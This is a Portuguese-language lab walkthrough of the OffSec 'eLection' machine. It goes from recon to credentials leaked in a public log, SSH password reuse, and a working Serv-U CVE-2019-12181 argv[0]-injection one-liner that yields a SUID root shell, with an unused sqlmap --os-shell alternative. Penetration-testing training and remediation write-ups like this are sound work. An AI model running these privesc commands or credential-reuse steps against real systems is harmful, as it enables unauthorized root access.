---
tags: [pentest, ctf, writeup, "OffSec", "eLection"]
alvo: "192.168.159.211"
hostname: "election"
plataforma: "OffSec (Proving Grounds)"
servico: "eLection 2.0 (Web Based Election System) + Serv-U FTP"
cve: "CVE-2019-12181"
nivel: "Intermediate"
status: "rooted"
data: "2026-08-20"
atacante_ip: "192.168.45.183"
---

# Walkthrough — eLection (192.168.159.211)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `servu_lpe.sh` (exploit de privesc do Serv-U copiado para o alvo). Nenhum outro artefato foi criado: o foothold saiu de credenciais vazadas em log + reuso no SSH, sem exploit próprio.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22/SSH (OpenSSH 7.6p1) + 80/HTTP (Apache 2.4.29, página default Ubuntu)
  → Enum web: robots.txt → /election/ = eLection 2.0 → log de sistema exposto
    → Foothold: /election/admin/logs/system.log vaza love:P@$$w0rd@123 → reuso no SSH → shell como love
      → Privesc: SUID root /usr/local/Serv-U/Serv-U (v15.1.6.25) → CVE-2019-12181 (argv[0] injection) → root
```

**Resumo executivo:** A máquina ensina que *enumeração > exploit*. A página web é a default do Apache — o achado real está no `robots.txt`, que aponta para a app **eLection**. Essa app registra logs num diretório público, e o log vaza a senha de um usuário em texto claro. A mesma senha é reusada no SSH (foothold direto, dispensando a SQLi autenticada da app). A escalação vem de um binário **Serv-U** com bit SUID e versão vulnerável a CVE-2019-12181, explorada por injeção no `argv[0]` para gerar um `/bin/bash` SUID root.

---

## Como pensar neste alvo

- **Observação inicial:** só 22 e 80 abertas; a porta 80 mostra a página *default* do Ubuntu/Apache ("It works"). Superfície aparentemente nula.
- **Restrição:** sem CMS visível na raiz do site; nenhum banner útil além das versões de Apache/SSH.
- **Pergunta ofensiva:** *"Se a raiz é a página default, o que mais está hospedado aqui?"* → checar `robots.txt` e arquivos padrão antes de gastar tempo com ferox.
- **Hipótese:** `robots.txt` lista `admin`, `wordpress`, `user`, `election` — nem todos existem; `election` é o único que responde 200 e revela uma app real.
- **Teste → resultado:** navegar `/election/` → título "Tripath Projects: Web Based Election System" = eLection 2.0. App conhecida com histórico de vazar credenciais em `logs/system.log`. Confirmado o vazamento → senha reutilizada no SSH.

---

## Conceitos para iniciante total

### Vazamento de credenciais por log exposto (Information Disclosure)

- **O que é:** a aplicação grava eventos (criação de usuário, logins) num arquivo de log que fica acessível pela web, sem autenticação.
- **Por que o bug existe:** o diretório `admin/logs/` foi deixado dentro do *web root* e servido pelo Apache; além disso a app registra a **senha em texto claro** ao criar o usuário — dois erros somados.
- **Efeito prático:** qualquer visitante lê o log e obtém a senha de um usuário legítimo.
- **Analogia:** é como uma loja que joga no lixo da calçada os recibos com a senha do cofre impressa — qualquer um que passe pega.

### Reuso de senha (Password Reuse)

- **O que é:** a mesma senha usada na aplicação web também vale para outra superfície (aqui, o SSH do sistema operacional).
- **Por que o bug existe:** o usuário `love` do SO e o usuário `love` da app compartilham a senha; nenhuma política impede isso.
- **Efeito prático:** credencial vazada de baixo impacto (web) vira acesso a shell (SSH) — pivot direto para o sistema.
- **Analogia:** usar a mesma chave para o carro e para a casa; roubaram a do carro, entraram na casa.

### SUID + injeção via `argv[0]` (CVE-2019-12181, Serv-U)

- **O que é:** o binário `Serv-U` tem o bit **SUID** (roda como root, dono do arquivo). Ao ser chamado com `-prepareinstallation`, ele monta e executa um comando de shell usando o **nome do processo** (`argv[0]`) sem sanitização.
- **Por que o bug existe:** o Serv-U passa `argv[0]` para dentro de uma string que acaba sendo executada por `/bin/sh -c`. Se controlarmos `argv[0]` (via `exec -a`), injetamos comandos que rodam como root.
- **Efeito prático:** copiamos `/bin/bash` para `/tmp/sh` e ligamos o SUID nele → shell root.
- **Analogia:** um formulário que imprime "seu nome" numa etiqueta e depois *executa* a etiqueta como comando; basta pôr um comando no campo "nome".

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.211` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | `election` (visto após shell; não precisou ir em /etc/hosts — acesso por IP direto) |
| Ferramentas usadas | `nmap, curl, whatweb, searchsploit, sshpass/ssh` |
| Wordlists | Nenhuma (não foi preciso ferox/gobuster — o vetor veio do robots.txt) |

> ⚠️ Variáveis (`192.168.159.211`, `192.168.45.183`) só aparecem aqui e nos pré-requisitos. No corpo, usam-se os valores reais.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.211
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 14.87 seconds
```

**O que observar:** apenas 22 (SSH) e 80 (HTTP). Sem SMB/DB/etc. → todo o ataque tende a passar pela web e reuso de credenciais no SSH.

**Decisão tomada:** seguir para etapa 2 com `-p22,80` (valores reais).

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.159.211.txt 192.168.159.211
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,80` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title` → "Apache2 Ubuntu Default Page" → **nenhum CMS na raiz**; a app está num subdiretório.
- OpenSSH 7.6p1 + Apache 2.4.29 → base Ubuntu 18.04 (sem CVE trivial nesses serviços).
- Sem redirecionamento → acesso por IP direto, sem vhost.

**Decisão tomada:** como a raiz é default, ir para enumeração de arquivos padrão (`robots.txt` e afins) antes de qualquer brute-force.

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar o que está hospedado além da página default.

**O que fazer:**

```bash
curl -sI http://192.168.159.211 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.159.211
```

| Comando | Objetivo |
|---|---|
| `curl -sI` | Só cabeçalhos — o servidor se apresenta aqui |
| `whatweb` | Fingerprint por assinaturas |

**Saída obtida:**

```
=== HEADERS ===
Server: Apache/2.4.29 (Ubuntu)
=== WHATWEB ===
http://192.168.159.211 [200 OK] Apache[2.4.29], HTTPServer[Ubuntu Linux][Apache/2.4.29 (Ubuntu)],
IP[192.168.159.211], Title[Apache2 Ubuntu Default Page: It works]
```

Nada além da default → checar arquivos sensíveis padrão.

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip index.php index.html readme.html sitemap.xml server-status; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.159.211/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

| Operador/flag | O que faz |
|---|---|
| `curl -so /dev/null` | `-s` silencioso, `-o /dev/null` descarta corpo |
| `-w "%{http_code}"` | Imprime só o código HTTP |
| `$(...)` | Captura a saída em `CODE` |
| `[ "$CODE" != "404" ] && echo` | Só imprime se não for 404 |

**Saída obtida:**

```
200 → robots.txt
200 → phpinfo.php
200 → index.html
403 → server-status
```

`robots.txt` e `phpinfo.php` existem → ler ambos.

```bash
curl -s http://192.168.159.211/robots.txt
```

**Saída obtida:**

```
admin
wordpress
user
election
```

`phpinfo.php` confirma **PHP 7.1.33**, `allow_url_include=On`, `allow_url_fopen=On` (útil se precisássemos de LFI→RCE; aqui não foi necessário).

Testando cada caminho do `robots.txt`:

```bash
for p in admin wordpress user election; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.159.211/$p/)
  echo "$CODE -> /$p/"
done
curl -s http://192.168.159.211/election/ | grep -iE "<title>|eLection"
```

**Saída obtida:**

```
404 -> /admin/
404 -> /wordpress/
404 -> /user/
200 -> /election/
    <title>Tripath Projects: Web Based Election System</title>
        <h1 class="slide-in">eLection</h1>
```

**Decisão: rodar feroxbuster/gobuster?** — **Não.** O CMS já está identificado (eLection 2.0). Conforme P2/P10 do CLAUDE.md: CMS conhecido → ir direto para exploit/enum específico, sem gastar ferox.

**O que observar manualmente:** eLection é uma app PHP com painel em `/election/admin/` e um diretório de logs conhecido (`/election/admin/logs/`).

**Decisão tomada:** mapear estrutura do `/election/` e caçar o log de sistema (vetor conhecido de vazamento).

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

**Hipótese/Objetivo:** o eLection 2.0 tem vulnerabilidade conhecida?

```bash
searchsploit election
```

**Saída obtida:**

```
eLection 2.0 - 'id' SQL Injection             | php/webapps/48122.txt
```

Lendo o `48122.txt`: a SQLi é em `POST /election/admin/ajax/op_kandidat.php` (`aksi=fetch&id=`) e é **autenticada** — exige sessão de admin. Ou seja, precisamos de credenciais antes. Em vez de forçar, buscamos o vetor de vazamento típico do eLection: o log de sistema exposto.

### Confirmar que o vetor existe no alvo

> P4 do CLAUDE.md — provar que o arquivo está lá antes de qualquer conclusão.

```bash
for p in "election/admin/" "election/admin/logs/" "election/admin/logs/system.log" \
         "election/admin/ajax/op_kandidat.php"; do
  CODE=$(curl -so /dev/null -w "%{http_code}" "http://192.168.159.211/$p")
  echo "$CODE -> /$p"
done
```

**Saída obtida:**

```
200 -> /election/admin/
200 -> /election/admin/logs/
200 -> /election/admin/logs/system.log
200 -> /election/admin/ajax/op_kandidat.php
```

O log de sistema responde 200. Ler:

```bash
curl -s http://192.168.159.211/election/admin/logs/system.log
```

**Saída obtida (dado bruto):**

```
[2020-01-01 00:00:00] Assigned Password for the user love: P@$$w0rd@123
[2020-04-03 00:13:53] Love added candidate 'Love'.
[2020-04-08 19:26:34] Love has been logged in from Unknown IP on Firefox (Linux).
```

**O que observar:** credencial em texto claro → usuário `love`, senha `P@$$w0rd@123`. Antes de mexer na SQLi autenticada, testar reuso no SSH (P6 — mais rápido).

### Execução do foothold (reuso de senha no SSH)

**O que fazer:**

```bash
sshpass -p 'P@$$w0rd@123' ssh -o StrictHostKeyChecking=no love@192.168.159.211 'id; hostname'
```

**Explicação:** não há payload/exploit — apenas autenticação SSH legítima com a senha vazada. `sshpass -p` injeta a senha não-interativamente; `-o StrictHostKeyChecking=no` aceita a host key na primeira conexão.

**Saída obtida:**

```
uid=1000(love) gid=1000(love) groups=1000(love),4(adm),24(cdrom),30(dip),33(www-data),46(plugdev),116(lpadmin),126(sambashare)
election
```

**Decisão tomada:** shell como `love` (grupos interessantes: `adm` e `www-data`) → estabilizar e enumerar para privesc.

---

## Fase 4 — Pós-exploração

**Estabilizar shell:** acesso já é um PTY completo via SSH (não foi preciso `python3 -c 'pty.spawn'`).

**Reconhecimento imediato:**

```bash
id && whoami && hostname
find / -maxdepth 4 -name "*.txt" 2>/dev/null | grep -iE "local|proof|user|flag"
cat /etc/passwd | grep -v nologin | grep -v false
```

**Saída obtida:**

```
uid=1000(love) ... groups=...,4(adm),...,33(www-data),...
election
/home/love/local.txt
/home/love/Desktop/user.txt
```

**Flag de usuário** (lida só após o `find` que a localizou — P9: conteúdo, não nome):

```bash
cat /home/love/local.txt
```

```
d6fb0fb03f1797f29e1b79be0e88a30d
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l`.

**Checklist (parar no primeiro que funcionar):**

```bash
echo 'P@$$w0rd@123' | sudo -S -l 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron*
```

| Comando | O que procura |
|---|---|
| `sudo -l` | Comandos sudo sem senha |
| `find / -perm -4000` | Binários SUID (rodam como dono) |
| `getcap -r /` | Capabilities perigosas |
| `/etc/crontab` | Tarefas agendadas como root |

**Saída obtida (recortada nos achados relevantes):**

```
=== SUDO -L ===
(vazio — love não tem entradas de sudo)

=== SUID ===
/usr/bin/passwd
/usr/bin/pkexec
/usr/bin/sudo
/usr/local/Serv-U/Serv-U          <-- NÃO-PADRÃO, alvo!
/usr/lib/policykit-1/polkit-agent-helper-1
...

=== CAPABILITIES ===
/usr/bin/gnome-keyring-daemon = cap_ipc_lock+ep
/usr/bin/mtr-packet = cap_net_raw+ep
```

**Vetor de privesc identificado:** o SUID `/usr/local/Serv-U/Serv-U` é um binário **não-padrão** de sistema. Confirmando a versão:

```bash
head -1 /usr/local/Serv-U/Serv-U-StartupLog.txt
ls -la /usr/local/Serv-U/Serv-U
```

```
[01] ... Serv-U File Server (64-bit) - Version 15.1 (15.1.6.25) - (C) 2017 SolarWinds ...
-rwsr-xr-x 1 root root 6319088 Nov 29  2017 /usr/local/Serv-U/Serv-U
```

**Serv-U 15.1.6.25** (< 15.1.7) → vulnerável a **CVE-2019-12181**. Buscando o PoC:

```bash
searchsploit Serv-U | grep -iE "priv|local"
```

```
Serv-U FTP Server - prepareinstallation Privi | linux/local/47072.rb
Serv-U FTP Server < 15.1.7 - Local Privilege  | linux/local/47009.c
Serv-U FTP Server < 15.1.7 - Local Privilege  | multiple/local/47173.sh
```

Usamos o `47173.sh` (variante bash, sem compilar). O núcleo dele é uma única linha que abusa do `argv[0]`. Conteúdo integral em [`Artefatos/servu_lpe.sh`](Artefatos/servu_lpe.sh).

**O que fazer (no alvo):**

```bash
/bin/bash -c 'exec -a "\";cp /bin/bash /tmp/sh; chown root /tmp/sh; chmod u+sx /tmp/sh;\"" /usr/local/Serv-U/Serv-U -prepareinstallation'
/tmp/sh -p -c 'id; cat /root/proof.txt'
```

**Explicação do payload:** `exec -a "<argv0>"` roda o Serv-U mas define o **nome do processo** (`argv[0]`) como `";cp /bin/bash /tmp/sh; chown root /tmp/sh; chmod u+sx /tmp/sh;"`. O código vulnerável do `-prepareinstallation` insere esse `argv[0]` dentro de um comando executado por `sh -c` **como root**, então nossos três comandos rodam com privilégio de root: copiam o bash, dão dono root e ligam o SUID. Depois, `/tmp/sh -p` mantém o euid=0 (o `-p` impede o bash de descartar privilégios).

**Saída obtida:**

```
=== /tmp/sh perms ===
-rwsr-xr-x 1 root root 1113504 Aug 21 05:51 /tmp/sh
=== ROOT CHECK ===
uid=1000(love) gid=1000(love) euid=0(root) groups=1000(love),...
ffd377f2573c1ad900ff1a2b0743dc01
```

`euid=0(root)` → root obtido.

**Flag de root:**

```bash
cat /root/proof.txt
```

```
ffd377f2573c1ad900ff1a2b0743dc01
```

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

O foothold poderia ter usado a SQLi autenticada (ExploitDB 48122) via Burp em vez do reuso de senha:

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`.
2. Logar no painel `/election/admin/` com `love:P@$$w0rd@123` e capturar o `PHPSESSID`.
3. Ir em Candidates; interceptar o `POST /election/admin/ajax/op_kandidat.php` (`aksi=fetch&id=256`).
4. Enviar para o Repeater e salvar a request em arquivo (`getcandidate`).
5. Passar ao sqlmap para `--os-shell`.

**🤖 Como eu fiz (equivalente headless):** não usei a SQLi — o reuso de senha no SSH deu shell direto, mais rápido e confiável:

```bash
sqlmap -r getcandidate --level=5 --risk=3 --os-shell -p id   # caminho alternativo não utilizado
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| SQLi do 48122 exige login | Vetor é autenticado | Buscar credenciais antes → achado no `system.log` |
| Poderia perder tempo com ferox | Página raiz é a default do Apache | `robots.txt` já entregou `/election/` — enumeração de arquivos padrão primeiro |
| `sudo -l` vazio | `love` sem regras sudo | Pivotar para SUID → Serv-U não-padrão |
| Confirmar versão do Serv-U | Banner não aparece no `--help` | Ler `Serv-U-StartupLog.txt` (mostra 15.1.6.25) |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Log com credencial exposto (`/election/admin/logs/system.log`) | App grava senha em texto claro e serve o diretório `logs/` pela web | Nunca logar segredos; mover `logs/` para fora do web root; negar acesso via Apache (`Require all denied`) |
| Reuso de senha web↔SSH | Mesma senha em superfícies distintas | Senhas únicas por serviço; MFA no SSH; desabilitar login por senha |
| Serv-U SUID vulnerável (CVE-2019-12181) | Binário SUID root com `argv[0]` injetável em `-prepareinstallation`; versão 15.1.6.25 desatualizada | Atualizar para ≥ 15.1.7; remover bit SUID (`chmod u-s`); rodar o serviço com usuário dedicado sem privilégios |

---

## Glossário

- **eLection** — aplicação PHP open-source "Web Based Election System" da Tripath Projects.
- **robots.txt** — arquivo que sugere aos crawlers o que indexar; frequentemente vaza caminhos "escondidos".
- **Information Disclosure** — exposição não intencional de dados sensíveis (aqui, senha em log público).
- **Password Reuse** — mesma credencial reaproveitada em serviços diferentes.
- **SUID** — bit que faz um binário executar com as permissões do dono (aqui, root).
- **`argv[0]`** — o "nome" com que um processo é invocado; manipulável via `exec -a`.
- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida.
- **CVE-2019-12181** — LPE no Serv-U FTP < 15.1.7 via `-prepareinstallation`.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **GTFOBins** — catálogo de binários Unix abusáveis (https://gtfobins.github.io).
- **PTY** — pseudo-terminal; shell interativo completo (o SSH já entrega um).
- **sshpass** — utilitário que fornece a senha ao SSH de forma não-interativa.
- **NSE** — Nmap Scripting Engine; scripts de enumeração/exploração do nmap (`-sC`).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] CMS identificado (eLection 2.0) → sem ferox desnecessário
- [x] Vetor confirmado no alvo (curl 200 no `system.log`) antes de agir
- [x] Credenciais testadas por reuso (SSH) antes de partir para a SQLi
- [x] `sudo -l` como primeiro check pós-shell
- [x] `find / -perm -4000` + capabilities checados
- [x] Flags localizadas por `find`, conteúdo lido (não confiar no nome)
- [x] Exploit de privesc salvo em `Artefatos/servu_lpe.sh`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (22,80) → nmap versões (OpenSSH 7.6p1 / Apache 2.4.29, página default)
  → curl -sI + whatweb (nada na raiz) → robots.txt → /election/ = eLection 2.0
    → confirmar vetor (curl 200 em /election/admin/logs/system.log)
      → vaza love:P@$$w0rd@123 → reuso no SSH → shell como love
        → sudo -l (vazio) → SUID /usr/local/Serv-U/Serv-U (15.1.6.25)
          → CVE-2019-12181 (argv[0] injection, 47173.sh) → /tmp/sh SUID → root
```
